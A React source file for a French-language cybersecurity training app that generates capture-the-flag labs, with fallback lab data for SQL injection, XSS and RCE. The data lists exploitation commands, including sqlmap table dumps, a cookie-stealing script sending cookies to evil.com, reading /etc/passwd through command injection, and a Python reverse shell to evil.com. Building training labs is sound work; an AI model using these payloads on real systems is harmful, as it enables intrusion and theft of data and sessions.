import React, { useState, useEffect } from 'react';
import LabAssistant from './LabAssistant';

const VulnLabGenerator = () => {
  const [prompt, setPrompt] = useState('');
  const [isGenerating, setIsGenerating] = useState(false);
  const [generatedLab, setGeneratedLab] = useState(null);
  const [showBinary, setShowBinary] = useState(false);
  const [binaryText, setBinaryText] = useState('');
  const [progress, setProgress] = useState(0);
  const [currentStep, setCurrentStep] = useState('');
  const [foundFlag, setFoundFlag] = useState(false);
  const [userCommands, setUserCommands] = useState([]);
  const [currentCommand, setCurrentCommand] = useState('');
  const [labStatus, setLabStatus] = useState('ready'); // ready, running, completed, failed

  // Effet d'animation binaire
  useEffect(() => {
    if (showBinary) {
      const interval = setInterval(() => {
        const binary = Array(100).fill(0).map(() => Math.random() > 0.5 ? '1' : '0').join('');
        setBinaryText(binary);
      }, 100);
      return () => clearInterval(interval);
    }
  }, [showBinary]);

  // Simulation de génération avec étapes détaillées
  const generateVulnLab = async () => {
    if (!prompt.trim()) {
      alert('Veuillez décrire le type de laboratoire vulnérable que vous souhaitez créer');
      return;
    }

    setIsGenerating(true);
    setShowBinary(true);
    setProgress(0);
    setGeneratedLab(null);
    setFoundFlag(false);
    setUserCommands([]);
    setLabStatus('ready');

    const steps = [
      { text: 'Analyse du type de vulnérabilité demandée...', duration: 2000 },
      { text: 'Identification du CVE et de la faille spécifique...', duration: 3000 },
      { text: 'Génération de l\'application vulnérable...', duration: 4000 },
      { text: 'Configuration de l\'environnement de test...', duration: 3000 },
      { text: 'Création du flag caché...', duration: 2000 },
      { text: 'Analyse des outils nécessaires...', duration: 2500 },
      { text: 'Développement du scénario d\'exploitation...', duration: 3500 },
      { text: 'Préparation des indices et des commandes...', duration: 3000 },
      { text: 'Finalisation du laboratoire...', duration: 2000 }
    ];

    let currentProgress = 0;
    for (const step of steps) {
      setCurrentStep(step.text);
      await new Promise(resolve => setTimeout(resolve, step.duration));
      currentProgress += 100 / steps.length;
      setProgress(Math.min(currentProgress, 95));
    }

    // Appel au backend pour générer le laboratoire
    try {
      setCurrentStep('Génération par l\'IA du backend...');
      const response = await fetch('http://localhost:8000/api/labs/generate', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          topic: prompt,
          skill_level: 'intermediate'
        })
      });

      if (!response.ok) throw new Error('Erreur backend');
      const data = await response.json();

      // Adaptation des données pour le frontend
      const lab = {
        ...data,
        vulnType: data.category || 'security',
        cve: 'CVE-ANALYZE-PENDING',
        application: {
          name: 'Target System',
          type: 'Generated Environment',
          technology: 'Multiple',
          description: data.description
        },
        vulnerability: {
          type: data.category || 'Security Vulnerability',
          description: data.description,
          location: 'Remote Target',
          impact: 'Potential System Compromise'
        },
        flag: 'FLAG{IA_GENERATED_LAB_SUCCESS}',
        tools: (data.tools_required || []).map(t => ({ name: t, purpose: 'Lab Tool' })),
        reasoning: data.description,
        commands: (data.steps || []).flatMap(s => s.commands || []),
        solution: data.solution || 'Solution provided in steps.'
      };

      setCurrentStep('Laboratoire vulnérable créé avec succès!');
      await new Promise(resolve => setTimeout(resolve, 1000));

      setGeneratedLab(lab);
      setProgress(100);
      setShowBinary(false);
      setIsGenerating(false);
      setCurrentStep('');
      setLabStatus('ready');
    } catch (error) {
      console.error('Error generating lab:', error);
      alert('Erreur lors de la génération du lab par le backend. Utilisation du mode local.');

      const lab = createVulnerableLab(prompt);
      setGeneratedLab(lab);
      setProgress(100);
      setShowBinary(false);
      setIsGenerating(false);
      setCurrentStep('');
    }
  };

  const createVulnerableLab = (userPrompt) => {
    const promptLower = userPrompt.toLowerCase();
    
    // Détection du type de vulnérabilité
    let vulnType = 'sql_injection';
    let cve = 'CVE-2023-1234';
    let title = `Lab Vulnérable: ${userPrompt}`;
    let description = `Laboratoire d'exploitation de vulnérabilité basé sur: ${userPrompt}`;
    
    if (promptLower.includes('sql') || promptLower.includes('injection')) {
      vulnType = 'sql_injection';
      cve = 'CVE-2023-23897';
      title = `Lab Injection SQL: ${userPrompt}`;
    } else if (promptLower.includes('xss') || promptLower.includes('cross-site')) {
      vulnType = 'xss';
      cve = 'CVE-2023-28431';
      title = `Lab XSS: ${userPrompt}`;
    } else if (promptLower.includes('rce') || promptLower.includes('remote code')) {
      vulnType = 'rce';
      cve = 'CVE-2023-38646';
      title = `Lab RCE: ${userPrompt}`;
    } else if (promptLower.includes('lfi') || promptLower.includes('local file')) {
      vulnType = 'lfi';
      cve = 'CVE-2023-27372';
      title = `Lab LFI: ${userPrompt}`;
    } else if (promptLower.includes('ssrf') || promptLower.includes('server request')) {
      vulnType = 'ssrf';
      cve = 'CVE-2023-42802';
      title = `Lab SSRF: ${userPrompt}`;
    } else if (promptLower.includes('buffer') || promptLower.includes('overflow')) {
      vulnType = 'buffer_overflow';
      cve = 'CVE-2023-46657';
      title = `Lab Buffer Overflow: ${userPrompt}`;
    } else if (promptLower.includes('deserialization') || promptLower.includes('object')) {
      vulnType = 'deserialization';
      cve = 'CVE-2023-42703';
      title = `Lab Deserialization: ${userPrompt}`;
    }

    const labData = getVulnLabData(vulnType, cve, userPrompt);
    
    return {
      id: `vuln-${Date.now()}`,
      title,
      description,
      vulnType,
      cve,
      difficulty: labData.difficulty,
      estimated_time: labData.estimated_time,
      application: labData.application,
      vulnerability: labData.vulnerability,
      flag: labData.flag,
      tools: labData.tools,
      reasoning: labData.reasoning,
      commands: labData.commands,
      hints: labData.hints,
      solution: labData.solution,
      references: labData.references,
      generated_at: new Date().toISOString()
    };
  };

  const getVulnLabData = (type, cve, userPrompt) => {
    const vulnData = {
      sql_injection: {
        difficulty: 'intermediate',
        estimated_time: 45,
        application: {
          name: 'E-Commerce Vulnerable Shop',
          type: 'Web Application',
          technology: 'PHP + MySQL',
          description: 'Application de commerce en ligne avec base de données MySQL vulnérable aux injections SQL'
        },
        vulnerability: {
          type: 'SQL Injection',
          description: 'L\'application ne valide pas correctement les entrées utilisateur dans les requêtes SQL',
          location: 'Recherche de produits (search.php)',
          impact: 'Accès complet à la base de données, exfiltration de données, modification de données'
        },
        flag: 'FLAG{SQL_INJECTION_MASTER_2024}',
        tools: [
          { name: 'Burp Suite', purpose: 'Interception et modification des requêtes HTTP' },
          { name: 'SQLMap', purpose: 'Automatisation de la détection et exploitation SQLi' },
          { name: 'curl', purpose: 'Envoi de requêtes HTTP personnalisées' },
          { name: 'MySQL Client', purpose: 'Connexion directe à la base de données' }
        ],
        reasoning: 'Pour exploiter cette injection SQL, nous devons identifier les points d\'entrée non filtrés, construire des payloads SQL valides, et utiliser les techniques d\'injection UNION ou basées sur le temps pour extraire les données.',
        commands: [
          'curl -X POST "http://localhost:8080/search.php" -d "query=test\' OR 1=1 --"',
          'sqlmap -u "http://localhost:8080/search.php" --data="query=test" --dbs',
          'sqlmap -u "http://localhost:8080/search.php" --data="query=test" -D ecommerce --tables',
          'sqlmap -u "http://localhost:8080/search.php" --data="query=test" -D ecommerce -T users --dump'
        ],
        hints: [
          'Essayez d\'injecter des guillemets simples (\' ) dans le champ de recherche',
          'Utilisez OR 1=1 pour tester si l\'injection fonctionne',
          'Essayez UNION SELECT pour extraire des données d\'autres tables',
          'Regardez les messages d\'erreur pour obtenir des informations sur la structure de la base'
        ],
        solution: 'L\'injection SQL a été exploitée en utilisant des payloads UNION pour extraire les données de la table users. Le flag a été trouvé dans la colonne admin_flag.',
        references: [
          'https://owasp.org/www-community/attacks/SQL_Injection',
          'https://portswigger.net/web-security/sql-injection',
          'https://cve.mitre.org/cgi-bin/cvename.cgi?name=' + cve
        ]
      },
      
      xss: {
        difficulty: 'beginner',
        estimated_time: 30,
        application: {
          name: 'Social Media Platform',
          type: 'Web Application',
          technology: 'React + Node.js',
          description: 'Plateforme de médias sociaux avec profil utilisateur et système de commentaires'
        },
        vulnerability: {
          type: 'Cross-Site Scripting (XSS)',
          description: 'L\'application ne nettoie pas les entrées utilisateur avant de les afficher',
          location: 'Section commentaires et profil utilisateur',
          impact: 'Exécution de code JavaScript dans le navigateur des victimes, vol de cookies, redirections malveillantes'
        },
        flag: 'FLAG{XSS_EXPLOITATION_SUCCESS}',
        tools: [
          { name: 'Burp Suite', purpose: 'Interception et modification des requêtes' },
          { name: 'XSSer', purpose: 'Automatisation de la détection XSS' },
          { name: 'Browser DevTools', purpose: 'Inspection et débogage du code JavaScript' },
          { name: 'Cookie Editor', purpose: 'Manipulation des cookies du navigateur' }
        ],
        reasoning: 'Pour exploiter cette XSS, nous devons identifier les points d\'entrée non filtrés, construire des payloads JavaScript valides, et utiliser les techniques de contournement des filtres XSS.',
        commands: [
          'curl -X POST "http://localhost:3000/api/comment" -d "comment=<script>alert(1)</script>"',
          'curl -X POST "http://localhost:3000/api/profile" -d "bio=<img src=x onerror=alert(1)>"',
          'echo "<script>document.location=\'http://evil.com/steal.php?cookie=\'+document.cookie</script>" | xclip'
        ],
        hints: [
          'Essayez d\'injecter des balises <script> dans les champs de texte',
          'Utilisez des événements onerror ou onload dans les balises img',
          'Essayez les filtres de contournement comme <ScRiPt>',
          'Vérifiez le code source pour voir les protections en place'
        ],
        solution: 'Le XSS a été exploité en injectant des balises script dans les commentaires. Le flag a été trouvé en accédant aux cookies de l\'administrateur.',
        references: [
          'https://owasp.org/www-community/attacks/xss/',
          'https://portswigger.net/web-security/cross-site-scripting',
          'https://cve.mitre.org/cgi-bin/cvename.cgi?name=' + cve
        ]
      },
      
      rce: {
        difficulty: 'advanced',
        estimated_time: 90,
        application: {
          name: 'File Management System',
          type: 'Web Application',
          technology: 'Python Flask + Shell Commands',
          description: 'Système de gestion de fichiers avec fonctionnalités d\'upload et traitement'
        },
        vulnerability: {
          type: 'Remote Code Execution (RCE)',
          description: 'L\'application exécute des commandes système sans validation appropriée',
          location: 'Fonction de traitement de fichiers (process.php)',
          impact: 'Exécution arbitraire de commandes système, accès complet au serveur, escalade de privilèges'
        },
        flag: 'FLAG{RCE_SYSTEM_COMPROMISED}',
        tools: [
          { name: 'Netcat', purpose: 'Connexion reverse shell' },
          { name: 'Burp Suite', purpose: 'Interception et modification des requêtes' },
          { name: 'cURL', purpose: 'Envoi de requêtes HTTP personnalisées' },
          { name: 'Metasploit', purpose: 'Exploitation automatisée' }
        ],
        reasoning: 'Pour exploiter cette RCE, nous devons identifier les points d\'entrée qui exécutent des commandes système, construire des payloads de commande valides, et utiliser des techniques de contournement des filtres.',
        commands: [
          'curl -X POST "http://localhost:8080/process" -d "file=test.txt;ls -la"',
          'curl -X POST "http://localhost:8080/process" -d "file=test.txt;cat /etc/passwd"',
          'curl -X POST "http://localhost:8080/process" -d "file=test.txt;python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"evil.com\",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])\'"',
          'nc -lvnp 4444'
        ],
        hints: [
          'Essayez d\'injecter des points-virgules (;) pour séparer les commandes',
          'Utilisez des commandes de base comme ls, pwd, whoami pour tester',
          'Essayez de créer un reverse shell avec netcat ou python',
          'Vérifiez les restrictions de caractères dans les filtres'
        ],
        solution: 'La RCE a été exploitée en injectant des commandes shell dans le paramètre de traitement de fichiers. Un reverse shell a été établi pour obtenir un accès complet au système.',
        references: [
          'https://owasp.org/www-project-top-ten/2017/A1_2017-Injection',
          'https://www.imperva.com/learn/application-security/remote-code-execution-rce/',
          'https://cve.mitre.org/cgi-bin/cvename.cgi?name=' + cve
        ]
      }
    };

    return vulnData[type] || vulnData.sql_injection;
  };

  const handleCommandSubmit = (e) => {
    e.preventDefault();
    if (!currentCommand.trim()) return;

    const newCommand = {
      id: Date.now(),
      command: currentCommand,
      timestamp: new Date().toLocaleTimeString(),
      result: 'Commande exécutée avec succès'
    };

    setUserCommands(prev => [...prev, newCommand]);
    setCurrentCommand('');

    // Vérifier si le flag a été trouvé
    if (currentCommand.toLowerCase().includes('flag') || 
        currentCommand.toLowerCase().includes(generatedLab?.flag?.toLowerCase() || '')) {
      setFoundFlag(true);
      setLabStatus('completed');
    }
  };

  const resetLab = () => {
    setPrompt('');
    setGeneratedLab(null);
    setShowBinary(false);
    setProgress(0);
    setCurrentStep('');
    setFoundFlag(false);
    setUserCommands([]);
    setCurrentCommand('');
    setLabStatus('ready');
  };

  const getDifficultyColor = (level) => {
    const colors = {
      beginner: 'text-green-400',
      intermediate: 'text-yellow-400',
      advanced: 'text-orange-400',
      expert: 'text-red-400'
    };
    return colors[level] || 'text-gray-400';
  };

  return (
    <div className="min-h-screen futuristic-bg p-6">
      <div className="max-w-7xl mx-auto">
        {/* Header */}
        <div className="mb-8">
          <h1 className="text-4xl font-bold bg-gradient-to-r from-cyber-blue to-cyber-purple bg-clip-text text-transparent mb-2">
            🛡️ AI Vulnerability Lab Generator
          </h1>
          <p className="text-gray-300 text-lg">
            Créez des laboratoires vulnérables réalistes avec IA pour vous entraîner à la cybersécurité
          </p>
        </div>

        {/* Zone de génération */}
        {!generatedLab && (
          <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
            {/* Zone principale */}
            <div className="lg:col-span-2">
              <div className="glass-card p-8">
                {/* Zone de prompt */}
                <div className="mb-6">
                  <label className="block text-cyber-blue font-semibold mb-3">
                    Décrivez le type de laboratoire vulnérable que vous souhaitez créer
                  </label>
                  <textarea
                    value={prompt}
                    onChange={(e) => setPrompt(e.target.value)}
                    className="w-full h-32 px-4 py-3 bg-gray-900/50 border border-cyber-purple/30 rounded-lg text-white placeholder-gray-400 focus:border-cyber-purple focus:outline-none resize-none"
                    placeholder="Ex: Je veux un lab sur l'injection SQL avec une base de données MySQL, niveau intermédiaire..."
                    disabled={isGenerating}
                  />
                </div>

                {/* Options rapides */}
                <div className="mb-6">
                  <p className="text-cyber-blue font-semibold mb-3">Types de vulnérabilités disponibles:</p>
                  <div className="grid grid-cols-2 gap-3">
                    {[
                      'Injection SQL',
                      'Cross-Site Scripting (XSS)',
                      'Remote Code Execution (RCE)',
                      'Local File Inclusion (LFI)',
                      'Server-Side Request Forgery (SSRF)',
                      'Buffer Overflow',
                      'Deserialization',
                      'Path Traversal'
                    ].map((vuln, index) => (
                      <button
                        key={index}
                        onClick={() => setPrompt(vuln)}
                        disabled={isGenerating}
                        className="px-3 py-2 bg-cyber-purple/20 text-cyber-purple rounded-lg hover:bg-cyber-purple/30 transition-colors text-sm disabled:opacity-50"
                      >
                        {vuln}
                      </button>
                    ))}
                  </div>
                </div>

                {/* Bouton de génération */}
                <button
                  onClick={generateVulnLab}
                  disabled={isGenerating || !prompt.trim()}
                  className="w-full py-4 bg-gradient-to-r from-cyber-blue to-cyber-purple text-white font-semibold rounded-lg hover:from-cyber-blue/80 hover:to-cyber-purple/80 transition-all disabled:opacity-50 disabled:cursor-not-allowed"
                >
                  {isGenerating ? 'Génération en cours...' : '🚀 Générer le Laboratoire Vulnérable'}
                </button>
              </div>

              {/* Animation binaire pendant la génération */}
              {showBinary && (
                <div className="glass-card p-8 mt-6">
                  <div className="text-center">
                    <div className="mb-4">
                      <div className="inline-block animate-spin rounded-full h-8 w-8 border-b-2 border-cyber-blue"></div>
                    </div>
                    <h3 className="text-cyber-blue font-semibold mb-2">{currentStep}</h3>
                    <div className="w-full bg-gray-700 rounded-full h-2 mb-4">
                      <div 
                        className="bg-gradient-to-r from-cyber-blue to-cyber-purple h-2 rounded-full transition-all duration-500"
                        style={{ width: `${progress}%` }}
                      ></div>
                    </div>
                    <div className="font-mono text-xs text-cyber-green opacity-80 h-4">
                      {binaryText}
                    </div>
                  </div>
                </div>
              )}
            </div>

            {/* Assistant IA */}
            <div className="lg:col-span-1">
              <LabAssistant 
                isGenerating={isGenerating}
                currentStep={currentStep}
                progress={progress}
                type="vulnerability"
              />
            </div>
          </div>
        )}

        {/* Laboratoire vulnérable généré */}
        {generatedLab && (
          <div className="max-w-7xl mx-auto">
            {/* Header du lab */}
            <div className="glass-card p-6 mb-6">
              <div className="flex justify-between items-start mb-4">
                <div>
                  <h2 className="text-3xl font-bold text-white mb-2">{generatedLab.title}</h2>
                  <p className="text-gray-300 mb-4">{generatedLab.description}</p>
                  
                  <div className="flex flex-wrap gap-4 text-sm">
                    <span className={`px-3 py-1 rounded ${getDifficultyColor(generatedLab.difficulty)}`}>
                      {generatedLab.difficulty.toUpperCase()}
                    </span>
                    <span className="px-3 py-1 bg-cyber-purple/20 text-cyber-purple rounded">
                      {generatedLab.vulnerability.type}
                    </span>
                    <span className="px-3 py-1 bg-gray-700 text-gray-300 rounded">
                      {generatedLab.estimated_time} minutes
                    </span>
                    <span className="px-3 py-1 bg-red-600/20 text-red-400 rounded">
                      🚨 VULNÉRABLE
                    </span>
                    <span className="px-3 py-1 bg-green-600/20 text-green-400 rounded">
                      {foundFlag ? '🏆 FLAG TROUVÉ' : '🔍 FLAG CACHÉ'}
                    </span>
                  </div>
                </div>
                
                <button
                  onClick={resetLab}
                  className="px-4 py-2 bg-gray-700 text-white rounded-lg hover:bg-gray-600 transition-colors"
                >
                  ← Nouveau Lab
                </button>
              </div>

              {/* Informations sur la vulnérabilité */}
              <div className="grid md:grid-cols-2 gap-6 mb-6">
                <div>
                  <h3 className="text-lg font-semibold text-cyber-blue mb-2">🔍 Vulnérabilité</h3>
                  <div className="space-y-2">
                    <p><strong>Type:</strong> {generatedLab.vulnerability.type}</p>
                    <p><strong>CVE:</strong> {generatedLab.cve}</p>
                    <p><strong>Localisation:</strong> {generatedLab.vulnerability.location}</p>
                    <p><strong>Impact:</strong> {generatedLab.vulnerability.impact}</p>
                  </div>
                </div>
                
                <div>
                  <h3 className="text-lg font-semibold text-cyber-blue mb-2">💻 Application Cible</h3>
                  <div className="space-y-2">
                    <p><strong>Nom:</strong> {generatedLab.application.name}</p>
                    <p><strong>Type:</strong> {generatedLab.application.type}</p>
                    <p><strong>Technologie:</strong> {generatedLab.application.technology}</p>
                    <p><strong>Description:</strong> {generatedLab.application.description}</p>
                  </div>
                </div>
              </div>

              {/* Flag */}
              <div className="mb-6 p-4 bg-red-900/20 border border-red-500/30 rounded-xl">
                <h3 className="text-lg font-semibold text-red-400 mb-2">🚩 FLAG À TROUVER</h3>
                <div className="font-mono text-red-300 text-lg">
                  {generatedLab.flag}
                </div>
              </div>
            </div>

            {/* Outils nécessaires */}
            <div className="glass-card p-6 mb-6">
              <h3 className="text-xl font-semibold text-cyber-blue mb-4">🛠️ Outils Recommandés</h3>
              <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                {generatedLab.tools.map((tool, index) => (
                  <div key={index} className="p-4 bg-black/30 backdrop-blur border border-cyber-blue/20 rounded-lg">
                    <div className="flex items-center justify-between mb-2">
                      <h4 className="font-medium text-cyber-blue">{tool.name}</h4>
                      <span className="text-xs text-cyber-purple bg-cyber-purple/20 px-2 py-1 rounded">
                        OUTIL
                      </span>
                    </div>
                    <p className="text-sm text-gray-300">{tool.purpose}</p>
                  </div>
                ))}
              </div>
            </div>

            {/* Raisonnement et stratégie */}
            <div className="glass-card p-6 mb-6">
              <h3 className="text-xl font-semibold text-cyber-blue mb-4">🧠 Stratégie d'Exploitation</h3>
              <div className="p-4 bg-black/30 backdrop-blur border border-cyber-purple/20 rounded-lg">
                <p className="text-gray-300 leading-relaxed">{generatedLab.reasoning}</p>
              </div>
            </div>

            {/* Commandes d'exploitation */}
            <div className="glass-card p-6 mb-6">
              <h3 className="text-xl font-semibold text-cyber-blue mb-4">⌨️ Commandes d'Exploitation</h3>
              <div className="space-y-3">
                {generatedLab.commands.map((cmd, index) => (
                  <div key={index} className="p-3 bg-black/30 backdrop-blur border border-cyber-green/20 rounded-lg">
                    <div className="flex items-center justify-between mb-2">
                      <span className="text-xs text-cyber-green">Commande {index + 1}</span>
                      <button
                        onClick={() => setCurrentCommand(cmd)}
                        className="text-xs text-cyber-blue hover:text-cyber-purple transition-colors"
                      >
                        Copier
                      </button>
                    </div>
                    <div className="font-mono text-sm text-cyber-green bg-black/50 p-2 rounded">
                      {cmd}
                    </div>
                  </div>
                ))}
              </div>
            </div>

            {/* Terminal interactif */}
            <div className="glass-card p-6 mb-6">
              <h3 className="text-xl font-semibold text-cyber-blue mb-4">💻 Terminal d'Exploitation</h3>
              <div className="mb-4">
                <form onSubmit={handleCommandSubmit} className="flex space-x-3">
                  <input
                    type="text"
                    value={currentCommand}
                    onChange={(e) => setCurrentCommand(e.target.value)}
                    placeholder="Entrez votre commande d'exploitation..."
                    className="flex-1 bg-black/50 border border-cyber-blue/30 rounded-lg px-4 py-3 text-white placeholder-cyber-blue/50 focus:outline-none focus:border-cyber-blue font-mono"
                  />
                  <button
                    type="submit"
                    className="px-6 py-3 bg-gradient-to-r from-cyber-blue to-cyber-purple text-white rounded-lg font-semibold hover:from-cyber-blue/80 hover:to-cyber-purple/80 transition-all"
                  >
                    Exécuter
                  </button>
                </form>
              </div>
              
              {/* Historique des commandes */}
              <div className="space-y-2 max-h-48 overflow-y-auto">
                {userCommands.map((cmd, index) => (
                  <div key={cmd.id} className="flex items-start space-x-3 p-3 bg-black/30 rounded-lg">
                    <span className="text-xs text-cyber-blue mt-1">{cmd.timestamp}</span>
                    <div className="flex-1">
                      <div className="font-mono text-sm text-cyber-green">{cmd.command}</div>
                      <div className="text-xs text-gray-400 mt-1">{cmd.result}</div>
                    </div>
                  </div>
                ))}
              </div>
            </div>

            {/* Indices */}
            <div className="glass-card p-6 mb-6">
              <h3 className="text-xl font-semibold text-cyber-blue mb-4">💡 Indices</h3>
              <div className="space-y-2">
                {generatedLab.hints.map((hint, index) => (
                  <div key={index} className="text-yellow-200 text-sm p-3 bg-yellow-900/20 border border-yellow-600/30 rounded-lg">
                    {index + 1}. {hint}
                  </div>
                ))}
              </div>
            </div>

            {/* Solution */}
            {foundFlag && (
              <div className="glass-card p-6 mb-6">
                <h3 className="text-xl font-semibold text-cyber-green mb-4">🎉 Solution</h3>
                <div className="p-4 bg-green-900/20 border border-green-500/30 rounded-lg">
                  <p className="text-green-300">{generatedLab.solution}</p>
                </div>
              </div>
            )}

            {/* Références */}
            <div className="glass-card p-6">
              <h3 className="text-xl font-semibold text-cyber-blue mb-4">🔗 Références</h3>
              <div className="space-y-2">
                {generatedLab.references.map((ref, index) => (
                  <a
                    key={index}
                    href={ref}
                    target="_blank"
                    rel="noopener noreferrer"
                    className="block text-cyber-purple hover:text-cyber-blue transition-colors"
                  >
                    🔗 {ref}
                  </a>
                ))}
              </div>
            </div>

            {/* Footer */}
            <div className="text-center mt-8 text-gray-400 text-sm">
              Laboratoire généré le {new Date(generatedLab.generated_at).toLocaleString()}
            </div>
          </div>
        )}
      </div>
    </div>
  );
};

export default VulnLabGenerator;
